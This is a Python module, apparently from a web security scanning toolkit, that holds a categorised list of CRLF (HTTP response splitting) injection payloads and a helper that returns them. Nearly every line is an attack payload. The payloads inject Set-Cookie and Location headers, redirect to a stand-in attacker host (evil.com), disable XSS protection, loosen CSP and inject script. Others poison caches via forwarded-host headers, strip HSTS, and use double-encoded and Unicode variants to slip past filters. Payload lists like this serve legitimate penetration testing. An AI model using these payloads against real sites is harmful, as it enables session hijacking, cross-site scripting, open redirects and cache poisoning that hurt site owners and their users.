# payloads/crlf.py
"""
Advanced CRLF Injection Payloads
- Covers raw \r\n, percent-encoded, double-encoded
- Injects headers (Set-Cookie, Location, XSS)
- Cache poisoning and open redirect probes
- Unicode/obfuscated variants
"""

crlf_payloads = {
    "basic": [
        "%0d%0aInjected-Header: test",
        "\r\nInjected-Header: test",
        "%0D%0AX-Test: injected",
        "%0d%0aSet-Cookie: crlf=1",
        "%0D%0ALocation: //evil.com",
    ],

    "xss_headers": [
        "%0d%0aX-XSS-Protection: 0",
        "%0d%0aContent-Security-Policy: script-src 'unsafe-inline' *",
        "%0d%0aSet-Cookie: session=abc; HttpOnly",
        "%0d%0aSet-Cookie: crlfxss=<script>alert(1)</script>",
        "%0d%0aContent-Type: text/html%0d%0a%0d%0a<script>alert(1)</script>",
    ],

    "cache_poisoning": [
        "%0d%0aX-Forwarded-Host: evil.com",
        "%0d%0aX-Accel-Redirect: http://evil.com/",
        "%0d%0aX-Original-URL: /admin",
        "%0d%0aX-Rewrite-URL: /evil",
    ],

    "double_encoded": [
        "%250d%250aSet-Cookie: test=1",  # double-encoded CRLF
        "%0d%0a%20%20X-Test: injected",  # prefixed spaces
        "%E5%98%8A%E5%98%8DSet-Cookie: test=1",  # Unicode overlong
    ],

    "unicode": [
        "\u000d\u000aSet-Cookie: test=1",
        "\u2028Set-Cookie: test=1",  # Unicode line separator
        "\u2029Set-Cookie: test=1",  # Unicode paragraph separator
    ],

    "special": [
        "%0d%0aRefresh: 0;url=http://evil.com",
        "%0d%0aLink: <http://evil.com>; rel=preload",
        "%0d%0aStrict-Transport-Security: max-age=0",
        "%0d%0aX-Frame-Options: ALLOWALL",
    ]
}


def get_crlf_payloads(category: str = None):
    """
    Retrieve CRLF injection payloads by category.
    :param category: optional category ('basic','xss_headers','cache_poisoning','double_encoded','unicode','special')
    :return: list of payloads
    """
    if category and category in crlf_payloads:
        return crlf_payloads[category]
    return [p for cat in crlf_payloads.values() for p in cat]
